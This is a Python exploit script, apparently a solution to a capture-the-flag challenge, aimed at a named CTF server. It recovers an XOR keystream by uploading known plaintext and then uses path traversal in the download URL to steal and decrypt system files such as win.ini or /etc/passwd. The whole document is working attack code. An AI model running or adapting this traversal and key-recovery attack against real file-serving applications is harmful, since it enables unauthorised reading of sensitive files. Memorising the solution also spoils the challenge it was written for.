import requests
import sys

# TARGET CONFIG
URL = "http://ctf.nexus-security.club:8080" # Update port if needed
TARGET_FILE = r"..\..\..\..\..\..\windows\win.ini" # Example for Windows
# TARGET_FILE = r"..\..\..\..\..\..\etc\passwd" # Example for Linux (if misconfigured)

def get_xor_key(session):
    """Recover the keystream by uploading known plaintext."""
    known_data = b"A" * 64
    
    # 1. Upload
    files = {'file': ('key_probe.txt', known_data)}
    try:
        r = session.post(f"{URL}/upload", files=files)
        r.raise_for_status()
    except Exception as e:
        print(f"[-] Upload failed: {e}")
        sys.exit(1)

    # 2. Download
    r = session.get(f"{URL}/download/key_probe.txt")
    if r.status_code != 200:
        print("[-] Could not download probe file.")
        sys.exit(1)
        
    encrypted_data = r.content
    
    # 3. Calculate Key (Known Plaintext XOR Ciphertext)
    # k = p ^ c
    key = bytearray()
    for i in range(len(known_data)):
        key.append(known_data[i] ^ encrypted_data[i])
        
    print(f"[+] Recovered XOR Key ({len(key)} bytes): {key.hex()}")
    return key

def download_file(session, key, filename):
    print(f"[*] Attempting to steal: {filename}")
    # We use path traversal in the URL
    url = f"{URL}/download/{filename}"
    
    r = session.get(url)
    if r.status_code != 200:
        print(f"[-] Failed to download. Status: {r.status_code}")
        # Note: server might return 500 if file doesn't exist
        return

    encrypted_content = r.content
    
    # Decrypt
    decrypted = bytearray()
    for i in range(len(encrypted_content)):
        decrypted.append(encrypted_content[i] ^ key[i % len(key)])
        
    print("-" * 30)
    try:
        print(decrypted.decode('utf-8'))
    except:
        print(f"[Binary Data]: {decrypted[:50]}...")
    print("-" * 30)

def main():
    s = requests.Session()
    key = get_xor_key(s)
    
    # Try to read specific sensitive files
    download_file(s, key, TARGET_FILE)

if __name__ == "__main__":
    main()